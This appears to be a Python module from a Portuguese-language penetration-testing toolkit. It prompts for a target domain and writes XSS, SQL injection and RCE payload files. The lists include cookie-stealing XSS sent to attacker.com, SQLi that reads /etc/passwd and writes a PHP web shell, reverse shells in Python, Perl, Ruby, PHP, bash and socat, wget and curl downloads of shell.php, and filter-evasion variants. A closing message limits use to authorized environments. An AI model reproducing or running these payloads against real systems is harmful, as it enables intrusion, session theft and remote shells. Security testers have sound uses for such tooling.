import os
import subprocess
import json
from modules.utils import create_domain_structure

with open("config.json", "r") as f:
    config = json.load(f)

SEC_LISTS_PATH = config["seclists_path"]
OUTPUT_DIR = config["output_directory"]

def generate_xss_payloads(target, domain_path):
    try:
        print("\n🔨 Gerando payloads XSS...")
        payloads_dir = os.path.join(domain_path, "payloads", "xss")
        os.makedirs(payloads_dir, exist_ok=True)
        
   
        basic_file = os.path.join(payloads_dir, "basic_xss.txt")
        with open(basic_file, "w") as f:
            f.write('''<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
javascript:alert('XSS')
'><script>alert('XSS')</script>
"><script>alert('XSS')</script>
<script>fetch('http://attacker.com?c='+document.cookie)</script>
<img src=x onerror="eval(atob('YWxlcnQoJ1hTUycp'))">
<svg><script>alert('XSS')</script>
<iframe src="javascript:alert('XSS')">''')
        print("✅ Payloads XSS básicos gerados!")
        
      
        advanced_file = os.path.join(payloads_dir, "advanced_xss.txt")
        with open(advanced_file, "w") as f:
            f.write('''<script>eval(atob('YWxlcnQoJ1hTUycp'))</script>
<img src=x onerror="(function(){window.location='http://attacker.com?c='+document.cookie})()">
<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>
<marquee onstart=alert('XSS')>
<details ontoggle=alert('XSS')>
<select autofocus onfocus=alert('XSS')>
<input autofocus onfocus=alert('XSS')>
<keygen autofocus onfocus=alert('XSS')>
<video><source onerror="javascript:alert('XSS')">
<audio src=x onerror=alert('XSS')>''')
        print("✅ Payloads XSS avançados gerados!")
        
        # Payloads para bypass
        bypass_file = os.path.join(payloads_dir, "bypass_xss.txt")
        with open(bypass_file, "w") as f:
            f.write('''<script>alert`XSS`</script>
<script>alert&lpar;'XSS'&rpar;</script>
<script>alert&#40;'XSS'&#41;</script>
<script>alert&#x28;'XSS'&#x29;</script>
<script>alert(/XSS/.source)</script>
<script>window['alert']('XSS')</script>
<script>this['alert']('XSS')</script>
<script>'alert\x28\x27XSS\x27\x29'</script>
<script>\u0061\u006C\u0065\u0072\u0074('XSS')</script>
<script>top['al'+'ert']('XSS')</script>''')
        print("✅ Payloads XSS para bypass gerados!")
        
        print(f"\n📁 Payloads XSS salvos em: {payloads_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar payloads XSS: {str(e)}")
        return False

def generate_sqli_payloads(target, domain_path):
    try:
        print("\n🔨 Gerando payloads SQL Injection...")
        payloads_dir = os.path.join(domain_path, "payloads", "sqli")
        os.makedirs(payloads_dir, exist_ok=True)
        
       
        basic_file = os.path.join(payloads_dir, "basic_sqli.txt")
        with open(basic_file, "w") as f:
            f.write('''1' OR '1'='1
1' OR '1'='1'--
' OR 1=1--
' OR 'x'='x
1' OR 1=1#
' UNION SELECT NULL--
admin' --
admin' #
admin'/*
' or 1=1/*
') or '1'='1--
1' ORDER BY 1--''')
        print("✅ Payloads SQLi básicos gerados!")
        
    
        advanced_file = os.path.join(payloads_dir, "advanced_sqli.txt")
        with open(advanced_file, "w") as f:
            f.write('''1' UNION SELECT table_name,NULL FROM information_schema.tables--
1' UNION SELECT column_name,NULL FROM information_schema.columns--
1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
1' AND (SELECT * FROM (SELECT(BENCHMARK(1000000,MD5('A'))))a)--
1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@version),0x7e))--
1' AND updatexml(1,CONCAT(0x7e,(SELECT @@version),0x7e),1)--
1' UNION ALL SELECT NULL,NULL,NULL,NULL,CONCAT(0x7e,version(),0x7e)--
1' AND (SELECT COUNT(*) FROM information_schema.columns GROUP BY CONCAT(0x7e,0x7e,VERSION(),0x7e,0x7e,FLOOR(RAND(0)*2)))--
1' UNION ALL SELECT LOAD_FILE('/etc/passwd')--
1' INTO OUTFILE '/var/www/html/shell.php' LINES TERMINATED BY '<?php system($_GET["cmd"]); ?>'--''')
        print("✅ Payloads SQLi avançados gerados!")
        
       
        bypass_file = os.path.join(payloads_dir, "bypass_sqli.txt")
        with open(bypass_file, "w") as f:
            f.write('''1'/*!50000UnIoN*//*!50000SeLeCt*/1,2,3--
1'+/*!50000UnIoN*/+/*!50000SeLeCt*/+1,2,3--
1'/*!12345UnIoN*//*!12345SeLeCt*/1,2,3--
1' /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2,3--
1' /*!UnIoN*/ /*!SeLeCt*/ 1,2,3--
1' /*!u%6eion*/ /*!s%65lect*/ 1,2,3--
1' un%69on se%6cect 1,2,3--
1' %55nion %53elect 1,2,3--
1' /**//*!12345UNION SELECT*//**/1,2,3--
1' /**//*!50000UNION SELECT*//**/1,2,3--''')
        print("✅ Payloads SQLi para bypass gerados!")
        
        print(f"\n📁 Payloads SQLi salvos em: {payloads_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar payloads SQLi: {str(e)}")
        return False

def generate_rce_payloads(target, domain_path):
    try:
        print("\n🔨 Gerando payloads RCE...")
        payloads_dir = os.path.join(domain_path, "payloads", "rce")
        os.makedirs(payloads_dir, exist_ok=True)
        
    
        basic_file = os.path.join(payloads_dir, "basic_rce.txt")
        with open(basic_file, "w") as f:
            f.write('''system('id');
passthru('id');
exec('id');
shell_exec('id');
`id`;
;id;
|id
||id
&id
&&id
%0Aid
`id`
$(id)
;id|
;`id`
;system('id')
;`id`;
;system('id');
;${system('id')};
cat /etc/passwd
whoami
uname -a
/bin/bash -i
nc -e /bin/bash attacker.com 4444''')
        print("✅ Payloads RCE básicos gerados!")
        
     
        advanced_file = os.path.join(payloads_dir, "advanced_rce.txt")
        with open(advanced_file, "w") as f:
            f.write('''python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("attacker.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);'
perl -e 'use Socket;$i="attacker.com";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
ruby -rsocket -e'f=TCPSocket.open("attacker.com",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
php -r '$sock=fsockopen("attacker.com",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
bash -i >& /dev/tcp/attacker.com/4444 0>&1
0<&196;exec 196<>/dev/tcp/attacker.com/4444; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/attacker.com/4444;cat <&5 | while read line; do $line 2>&5 >&5; done
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:attacker.com:4444
wget http://attacker.com/shell.php -O /tmp/shell.php
curl http://attacker.com/shell.php -o /tmp/shell.php''')
        print("✅ Payloads RCE avançados gerados!")
        

        bypass_file = os.path.join(payloads_dir, "bypass_rce.txt")
        with open(bypass_file, "w") as f:
            f.write('''c${IFS}at${IFS}/etc/passwd
cat${IFS}/etc/passwd
c'a't${IFS}/etc/passwd
c"a"t${IFS}/etc/passwd
c\at${IFS}/etc/passwd
/???/??t${IFS}/???/??ss??
$(c'a't${IFS}/etc/passwd)
`c'a't${IFS}/etc/passwd`
$(c"a"t${IFS}/etc/passwd)
`c"a"t${IFS}/etc/passwd`
w\ho\am\i
/\b\i\n/\b\a\s\h
p\yt\ho\n${IFS}-c${IFS}'print("RCE")'
$(python${IFS}-c${IFS}'print("RCE")')
`python${IFS}-c${IFS}'print("RCE")'`''')
        print("✅ Payloads RCE para bypass gerados!")
        
        print(f"\n📁 Payloads RCE salvos em: {payloads_dir}")
        return True
        
    except Exception as e:
        print(f"❌ Erro ao gerar payloads RCE: {str(e)}")
        return False

def run():
    print("\n🔨 Gerador de Payloads")
    print("=" * 50)
    print("\nEste módulo gera diferentes tipos de payloads:")
    print("\n1. Cross-Site Scripting (XSS)")
    print("   - Payloads básicos")
    print("   - Payloads avançados")
    print("   - Técnicas de bypass")
    
    print("\n2. SQL Injection (SQLi)")
    print("   - Payloads básicos")
    print("   - Payloads avançados")
    print("   - Técnicas de bypass")
    
    print("\n3. Remote Code Execution (RCE)")
    print("   - Payloads básicos")
    print("   - Payloads avançados")
    print("   - Técnicas de bypass")
    
    target = input("\n📌 Digite o domínio alvo: ")
    if not target:
        print("❌ Alvo não pode estar vazio!")
        return
    
    domain_path = create_domain_structure(target)
    payloads_generated = []
    
    while True:
        print("\n🔨 Tipos de Payloads Disponíveis:")
        print("1. Cross-Site Scripting (XSS)")
        print("2. SQL Injection (SQLi)")
        print("3. Remote Code Execution (RCE)")
        print("0. Voltar ao menu principal")
        
        choice = input("\nEscolha uma opção (0-3): ")
        
        if choice == "0":
            break
            
        if choice == "1":
            print("\n📝 Payloads XSS incluem:")
            print("- Injeção de scripts")
            print("- Roubo de cookies")
            print("- Técnicas de evasão")
            
            if generate_xss_payloads(target, domain_path):
                payloads_generated.append("xss")
                
        elif choice == "2":
            print("\n📝 Payloads SQLi incluem:")
            print("- Injeção de consultas")
            print("- Extração de dados")
            print("- Técnicas de evasão")
            
            if generate_sqli_payloads(target, domain_path):
                payloads_generated.append("sqli")
                
        elif choice == "3":
            print("\n📝 Payloads RCE incluem:")
            print("- Execução de comandos")
            print("- Reverse shells")
            print("- Técnicas de evasão")
            
            if generate_rce_payloads(target, domain_path):
                payloads_generated.append("rce")
                
        else:
            print("\n❌ Opção inválida! Tente novamente.")
            continue
        
        next_choice = input("\n⚡ Deseja gerar outro tipo de payload? (s/n): ").lower()
        if next_choice != 's':
            break
    

    if payloads_generated:
        print("\n📊 Resumo da Geração")
        print("=" * 50)
        payloads_dir = os.path.join(domain_path, "payloads")
        
        print(f"\n📁 Diretório base: {payloads_dir}")
        print("🛠️ Payloads gerados:")
        
        for payload_type in payloads_generated:
            payload_dir = os.path.join(payloads_dir, payload_type)
            payloads = os.listdir(payload_dir)
            print(f"\n{payload_type.upper()}:")
            for payload in payloads:
                print(f"  • {payload}")
        
        print("\n⚠️ ATENÇÃO:")
        print("- Use estes payloads apenas em ambientes autorizados")
        print("- Teste com cuidado para evitar danos")
        print("- Mantenha os arquivos seguros")
    else:
        print("\n⚠️ Nenhum payload foi gerado.")
    
    print("\n🔄 Retornando ao menu principal...")
